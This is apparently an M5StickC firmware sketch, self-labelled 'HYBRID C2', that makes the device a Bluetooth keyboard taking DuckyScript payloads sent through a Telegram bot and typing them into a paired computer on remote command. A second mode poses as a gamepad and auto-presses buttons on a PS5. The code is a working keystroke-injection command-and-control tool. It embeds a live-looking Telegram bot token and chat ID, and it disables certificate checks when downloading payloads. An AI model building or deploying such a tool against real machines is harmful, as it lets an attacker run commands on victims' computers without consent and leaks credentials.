#include <M5StickC.h>
#include <BleKeyboard.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <UniversalTelegramBot.h>
#include <SPIFFS.h>
#include <HTTPClient.h>
#include <BleGamepad.h>

const char* ssid = "M5stick";
const char* password = "12345678";
const char* botToken = "9183232829:AAEHKSbykIE0YODvKVMZEJIz1aS7fIGAq1I";
const String chatId = "6372925425";

enum Mode { PC_MODE, PS5_MODE };
Mode currentMode = PC_MODE;

WiFiClientSecure secured_client;
UniversalTelegramBot bot(botToken, secured_client);
BleKeyboard bleKeyboard("M5 Keyboard", "Sam", 100);
int botRequestDelay = 1000;
unsigned long lastTimeBotRan;

BleGamepad bleGamepad("M5 PS5", "Sam", 100);
bool ps5Connected = false;

void setup() {
    M5.begin();
    M5.Lcd.setRotation(3);
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.setTextSize(1);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("HYBRID C2 INIT...");
    
    if (!SPIFFS.begin(true)) {
        M5.Lcd.println("SPIFFS Mount Failed");
    }
    
    startPCmode();
}

void loop() {
    M5.update();
    
    if (M5.BtnA.wasPressed()) {
        if (currentMode == PC_MODE) {
            stopPCmode();
            startPS5mode();
        } else {
            stopPS5mode();
            startPCmode();
        }
        delay(1000);
    }
    
    if (currentMode == PC_MODE) {
        if (millis() - lastTimeBotRan > botRequestDelay) {
            int numNewMessages = bot.getUpdates(bot.last_message_received + 1);
            while (numNewMessages) {
                handleNewMessages(numNewMessages);
                numNewMessages = bot.getUpdates(bot.last_message_received + 1);
            }
            lastTimeBotRan = millis();
        }
    } else if (currentMode == PS5_MODE) {
        handlePS5();
    }
}

void startPCmode() {
    currentMode = PC_MODE;
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("MODE: PC C2");
    
    WiFi.mode(WIFI_STA);
    WiFi.begin(ssid, password);
    M5.Lcd.print("WiFi...");
    while (WiFi.status() != WL_CONNECTED) { delay(500); M5.Lcd.print("."); }
    M5.Lcd.println("\nWiFi OK");
    
    bleKeyboard.begin(); // Включаем клавиатуру
    secured_client.setCACert(TELEGRAM_CERTIFICATE_ROOT);
    bot.sendMessage(chatId, "PC C2 ONLINE. Send .txt file or /scripts", "");
}

void stopPCmode() {
    bleKeyboard.end(); // Выключаем клавиатуру
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.println("WiFi OFF");
}

void handleNewMessages(int numNewMessages) {
    for (int i = 0; i < numNewMessages; i++) {
        String chat_id = String(bot.messages[i].chat_id);
        if (chat_id != chatId) continue;

        String text = bot.messages[i].text;
        
        if (text == "/scripts") {
            File root = SPIFFS.open("/");
            File file = root.openNextFile();
            String list = "Available scripts:\n";
            while (file) {
                list += "/run_" + String(file.name()) + "\n";
                file = root.openNextFile();
            }
            bot.sendMessage(chatId, list, "");
        }
        else if (text.startsWith("/run_")) {
            String filename = text.substring(5);
            if (!filename.startsWith("/")) filename = "/" + filename;
            File script = SPIFFS.open(filename, "r");
            if (script) {
                bot.sendMessage(chatId, "Executing...", "");
                executeDuckyScript(script);
                script.close();
                bot.sendMessage(chatId, "Finished.", "");
            }
        }
        else if (bot.messages[i].type == "document") {
            String file_id = bot.messages[i].file_id;
            String file_name = bot.messages[i].file_name;
            if (file_name.endsWith(".txt")) {
                downloadAndSaveFile(file_id, file_name);
            }
        }
    }
}

void downloadAndSaveFile(String file_id, String file_name) {
    HTTPClient http;
    WiFiClientSecure client;
    client.setInsecure();
    String getFileUrl = "https://api.telegram.org/bot" + String(botToken) + "/getFile?file_id=" + file_id;
    http.begin(client, getFileUrl);
    if (http.GET() == 200) {
        String payload = http.getString();
        int pathStart = payload.indexOf("\"file_path\":\"") + 13;
        int pathEnd = payload.indexOf("\"", pathStart);
        String file_path = payload.substring(pathStart, pathEnd);
        String downloadUrl = "https://api.telegram.org/file/bot" + String(botToken) + "/" + file_path;
        http.begin(client, downloadUrl);
        if (http.GET() == 200) {
            File f = SPIFFS.open("/" + file_name, "w");
            http.writeToStream(&f);
            f.close();
            bot.sendMessage(chatId, "Saved: " + file_name, "");
        }
    }
    http.end();
}

void executeDuckyScript(File script) {
    while (script.available()) {
        String line = script.readStringUntil('\n');
        line.trim();
        if (line.length() == 0 || line.startsWith("REM")) continue;
        
        if (line.startsWith("STRING ")) bleKeyboard.print(line.substring(7));
        else if (line.startsWith("DELAY ")) delay(line.substring(6).toInt());
        else if (line == "ENTER") bleKeyboard.write(KEY_RETURN);
        else if (line.startsWith("GUI ")) {
            bleKeyboard.press(KEY_LEFT_GUI);
            bleKeyboard.press(line.charAt(4));
            bleKeyboard.releaseAll();
        }
        delay(100);
    }
}

void startPS5mode() {
    currentMode = PS5_MODE;
    M5.Lcd.fillScreen(BLUE);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("MODE: PS5 PAD");
    M5.Lcd.println("Pairing...");
    
    BleGamepadConfiguration bleGamepadConfig;
    bleGamepadConfig.setAutoReport(false);
    bleGamepadConfig.setControllerType(CONTROLLER_TYPE_GAMEPAD);
    bleGamepadConfig.setButtonCount(16);
    bleGamepad.begin(&bleGamepadConfig);
}

void stopPS5mode() {
    bleGamepad.end();
    ps5Connected = false;
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.println("BT OFF");
}

void handlePS5() {
    if (bleGamepad.isConnected()) {
        if (!ps5Connected) {
            ps5Connected = true;
            M5.Lcd.fillScreen(GREEN);
            M5.Lcd.setCursor(0, 10);
            M5.Lcd.println("PS5 CONNECTED!");
            delay(1000);
            
            M5.Lcd.println("Pressing PS...");
            bleGamepad.press(BUTTON_16);
            delay(500);
            bleGamepad.release(BUTTON_16);
            delay(5000);
            
            M5.Lcd.println("Launching...");
            for (int i = 0; i < 3; i++) {
                bleGamepad.setAxes(0, 0, 0, 0, 0, 0, 0, -32767);
                delay(200);
                bleGamepad.setAxes(0, 0, 0, 0, 0, 0, 0, 0);
                delay(300);
            }
            bleGamepad.press(BUTTON_1);
            delay(500);
            bleGamepad.release(BUTTON_1);
            
            M5.Lcd.println("DONE");
        }
    }
}